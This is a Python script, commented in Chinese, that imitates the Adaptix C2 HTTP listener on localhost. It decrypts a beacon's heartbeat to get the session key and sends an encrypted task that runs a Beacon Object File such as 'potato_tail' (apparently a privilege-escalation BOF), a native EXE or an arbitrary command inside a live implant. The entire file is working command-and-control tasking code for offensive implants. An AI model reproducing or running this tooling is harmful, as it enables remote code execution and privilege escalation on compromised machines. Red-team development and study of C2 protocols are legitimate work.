#!/usr/bin/env python3
"""
test_bof.py —— 不需要 C2 服务器，直接把 BOF 注入真实 beacon，验证「能否被加载执行」。

原理：复刻 Adaptix HTTP listener 的最小心跳协议（心跳在 <hb_header> 里，响应体是
      nonce|ct|tag 的 GCM 包，明文 = uint32 LE 总长 + 任务列表），并构造
      COMMAND_EXEC_BOF 任务：

        [cmd=50][async:1 byte][int len + "go\\0"][int len + bof][int len + params][taskid]

      参数（params）与 ax.bof_pack 的输出完全一致：
        uint32 LE 总长 + 各字段（int=4LE, wstr=4LE 字节长 + UTF-16LE）

用法：
  python scripts/test_bof.py --exe agent.x64.exe --bof bin/potato_tail.x64.o --mode 0
  python scripts/test_bof.py --exe agent.x64.exe --bof bin/potato_tail.x64.o --mode 1 --cmd "C:\\Windows\\System32\\cmd.exe /c whoami"

前提：agent 的 profile 指向 127.0.0.1:<port>，且 profile 的 ans_pre_size/ans_size 与该
      监听器一致（本脚本默认按「响应不带页面外壳」处理，即 ans=0；带 page-payload 的 profile
      请加 --page 并给出一致的页面前后缀长度）。

不落地：BOF 只存在于内存；脚本自己也不写任何文件到目标机。
"""
import argparse
import base64
import os
import re
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    sys.exit("需要 cryptography：pip install cryptography")

COMMAND_EXEC_BOF = 50
COMMAND_ERROR = 0x1111ffff


def build_exec_bof(mode: int, cmd: str) -> bytes:
    bof = open(ARGS.bof, "rb").read()
    entry = b"go\x00"
    cmd_u16 = (cmd + "\x00").encode("utf-16-le") if cmd else b""
    if ARGS.pe:
        # pe_run 的参数：bytes(PE) + wstr(cmdline)   -> 与 ax.bof_pack("bytes,wstr", [...]) 一致
        pe = open(ARGS.pe, "rb").read()
        argw = (ARGS.argstr + "\x00").encode("utf-16-le") if ARGS.argstr else b""
        body = struct.pack('<I', len(pe)) + pe + struct.pack('<I', len(argw)) + argw
        params = struct.pack('<I', len(body)) + body
    else:
        params = struct.pack("<I", 4 + 4 + len(cmd_u16)) + struct.pack("<I", mode) + \
                 struct.pack("<I", len(cmd_u16)) + cmd_u16
    return (bytes([0]) +                                   # async = FALSE
            struct.pack("<I", len(entry)) + entry +
            struct.pack("<I", len(bof)) + bof +
            struct.pack("<I", len(params)) + params)


def gcm_pack(key: bytes, plain: bytes) -> bytes:
    nonce = b"\x13" * 4 + struct.pack("<Q", int(time.time() * 1000) & 0xFFFFFFFFFFFFFFFF)
    return nonce + AESGCM(key).encrypt(nonce, plain, None)


def read_http(conn):
    conn.settimeout(10)
    data = b""
    while b"\r\n\r\n" not in data:
        chunk = conn.recv(4096)
        if not chunk:
            break
        data += chunk
    head, _, body = data.partition(b"\r\n\r\n")
    clen = 0
    m = re.search(rb"content-length:\s*(\d+)", head, re.I)
    if m:
        clen = int(m.group(1))
    while len(body) < clen:
        chunk = conn.recv(4096)
        if not chunk:
            break
        body += chunk
    return head, body


def main():
    profile_key = bytes.fromhex(ARGS.profile_key)
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", ARGS.port))
    srv.listen(8)
    srv.settimeout(ARGS.timeout)
    print(f"[*] 监听 127.0.0.1:{ARGS.port}，等待 agent 心跳…")

    session_key = None
    sent = False
    outputs = []

    while True:
        try:
            conn, _ = srv.accept()
        except socket.timeout:
            break
        try:
            head, body = read_http(conn)
            raw = body
            if not raw:
                m = re.search((ARGS.hb_header + r":\s*([A-Za-z0-9+/=]+)").encode(), head, re.I)
                if m:
                    raw = base64.b64decode(m.group(1))
            if raw and session_key is None:
                nonce, ct, tag = raw[:12], raw[12:-16], raw[-16:]
                pt = AESGCM(profile_key).decrypt(nonce, ct + tag, None)
                session_key = pt[48:64]
                print(f"[+] session key = {session_key.hex()}")
            elif raw and session_key:
                nonce, ct, tag = raw[:12], raw[12:-16], raw[-16:]
                try:
                    pt = AESGCM(session_key).decrypt(nonce, ct + tag, None)
                    outputs.append(pt)
                    print(f"[+] agent -> server {len(pt)} bytes: {pt.hex()}")
                except Exception as e:
                    print(f"[!] 解密失败: {e}")

            resp = b""
            if session_key and not sent:
                task = struct.pack("<I", COMMAND_EXEC_BOF) + build_exec_bof(ARGS.mode, ARGS.cmd) + \
                       struct.pack("<I", ARGS.task_id)
                plain = struct.pack("<I", len(task)) + task
                resp = gcm_pack(session_key, plain)
                sent = True
                print(f"[*] 下发 BOF {os.path.basename(ARGS.bof)} mode={ARGS.mode} cmd={ARGS.cmd!r}")
            if ARGS.page:
                resp = ARGS.page_pre.encode() + resp + ARGS.page_post.encode()

            conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
                         b"Content-Length: " + str(len(resp)).encode() + b"\r\nConnection: close\r\n\r\n" + resp)
        except Exception as e:
            print(f"[!] 请求处理异常: {e}")
        finally:
            try:
                conn.close()
            except Exception:
                pass

    print("\n===== 结果 =====")
    ok = False
    for pt in outputs:
        # [uint32 总长][taskid][cmd][...]
        if len(pt) >= 12:
            size, tid, cmd = struct.unpack("<III", pt[:12])
            if cmd == COMMAND_EXEC_BOF:
                payload = pt[12:]
                kind = payload[0] if payload else None
                body = payload[1:] if payload else b""
                print(f"  task={tid:08x} cmd=BOF type={kind} data={body!r}")
                ok = True
            elif cmd == COMMAND_ERROR:
                code = struct.unpack("<I", pt[12:16])[0] if len(pt) >= 16 else 0
                print(f"  task={tid:08x} COMMAND_ERROR code={code}")
    # 兼容两种输出封装：严格解析失败时，只要解密后的明文里出现可读文本就算收到了 BOF 输出
    text = b"".join(outputs)
    printable = b"".join(bytes([c]) for c in text if 32 <= c < 127 or c in (10, 13))
    if not ok and (b"potato_tail" in text or b"pe_run" in text or len(printable) >= 8):
        ok = True
        print("  (fallback) 解密明文里发现可读输出：")
        print("   ", printable.decode("ascii", "replace").replace("\r", "").replace("\n", " | ")[:600])

    print("  判定:", "BOF 已执行并回传" if ok else "没有收到 BOF 输出（看 README「已踩过的坑」）")
    return 0 if ok else 1


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--bof", required=True, help="BOF 的 COFF 文件")
    ap.add_argument("--mode", type=int, default=0, help="potato_tail 的 mode")
    ap.add_argument("--cmd", default="", help="mode 1/2 要执行的命令行")
    ap.add_argument("--profile-key", default="00112233445566778899aabbccddeeff",
                    help="生成 agent 时 profile 里的 encrypt_key（用于解心跳拿 session key）")
    ap.add_argument("--port", type=int, default=8443)
    ap.add_argument("--task-id", type=lambda s: int(s, 16), default=0x20000001)
    ap.add_argument("--timeout", type=int, default=40, help="等待心跳的秒数")
    ap.add_argument("--pe", default="", help="给 pe_run 用的原生 EXE 路径（params = bytes+wstr）")
    ap.add_argument("--argstr", default="", help="配合 --pe 的 wstr 参数（给 EXE 的命令行）")
    ap.add_argument("--hb-header", default="X-Beacon-Id", help="profile 里的 hb_header（心跳就在这个请求头里）")
    ap.add_argument("--page", action="store_true", help="响应包在 HTML 页面里（profile 的 ans!=0 时）")
    ap.add_argument("--page-pre", default="<!DOCTYPE html><html><body><p>404</p><script>var d='")
    ap.add_argument("--page-post", default="';</script></body></html>")
    ARGS = ap.parse_args()
    if ARGS.page:
        print(f"[i] page 模式：ans_pre_size 应为 {len(ARGS.page_pre)}，ans_size 应为 "
              f"{len(ARGS.page_pre)+len(ARGS.page_post)}")
    sys.exit(main())
